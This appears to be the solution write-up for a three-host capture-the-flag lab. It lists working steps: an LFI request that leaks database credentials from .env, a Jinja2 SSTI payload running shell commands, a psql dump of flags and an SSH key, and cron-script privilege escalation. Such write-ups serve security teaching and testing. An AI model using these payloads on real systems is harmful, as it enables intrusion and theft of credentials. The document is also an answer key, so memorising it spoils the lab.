# lab-corp-breach — solution

A three-host lab. Networks: `dmz` (web + attackbox) and `internal` (web + db + admin).
Only **web** straddles both, so every route to `db`/`admin` goes through web.

Three flags: `web` (foothold), `db` (database), `root` (admin host).

```
attackbox ──dmz── web ──internal── db
                   └──internal── admin
```

## 1. Foothold — LFI on the portal (`web` flag)

`/download?file=` joins your input onto the app root with no sanitisation:

```
GET /download?file=.env
```

returns `/app/.env`:

```
DB_HOST=db
DB_NAME=corp
DB_USER=corp_app
DB_PASSWORD=<leaked>
FLAG_WEB_PROOF=<FLAG_WEB>     # the web flag
```

(`/status?url=` is a bonus SSRF: from the attackbox you can reach internal services through it,
e.g. `?url=http://db:5432` to confirm the host is alive.)

## 2. RCE on web — Jinja2 SSTI

`/dev/render?tpl=` renders a user-supplied template. Classic SSTI gadget:

```
GET /dev/render?tpl={{lipsum.__globals__['os'].popen('id').read()}}
```

runs commands as `www-data` on web. web ships `psql` and `ssh`, and sits on `internal`, so it is the
pivot point. A reverse shell to the attackbox on `dmz` also works (ICC is on).

## 3. Database — psql with the leaked creds (`db` flag)

From the web RCE:

```
PGPASSWORD=<leaked> psql -h db -U corp_app -d corp -t -A -c "SELECT value FROM secrets WHERE name='db_flag'"
```

yields `FLAG_DB`. The `admins` table also holds an **SSH private key** for user `ops`:

```
psql ... -c "SELECT ssh_key FROM admins WHERE username='ops'"   # save to a file, chmod 600
```

## 4. Admin host — SSH as ops, then cron privesc (`root` flag)

From web, SSH into admin with the looted key (key auth only):

```
ssh -i ops_key ops@admin
```

A root cron job runs `/opt/backup/backup.sh` **every minute**, and the script is world-writable
(0777). Append a command and wait one tick:

```
echo 'cat /root/root.txt > /tmp/root_flag.txt; chmod 644 /tmp/root_flag.txt' >> /opt/backup/backup.sh
# ~60s later:
cat /tmp/root_flag.txt     # FLAG_ROOT
```

## Alternative routes

- **SSRF instead of RCE for recon:** `/status?url=` reaches `db`/`admin` from the attackbox without
  a shell on web, useful for mapping the internal network before committing to the SSTI.
- **Manual pivot:** instead of driving everything through the SSTI, drop a reverse shell from web to
  the attackbox and run the `psql`/`ssh` steps interactively.

## Notes

- Flags never appear in any process environment: web writes `.env` then drops to `www-data` under
  `env -i`; db unsets `FLAG_DB` before `postgres` starts; admin writes `root.txt` then launches
  sshd/cron under `env -i`.
- db port 5432 is never published; admin has no exposed port. Both are reachable only from
  `internal`, i.e. only after landing on web.
- `solve.py` automates steps 1–4 from the attackbox (LFI → SSTI → psql → ssh → cron) and compares
  the three recovered flags against `EXPECTED_FLAGS`.
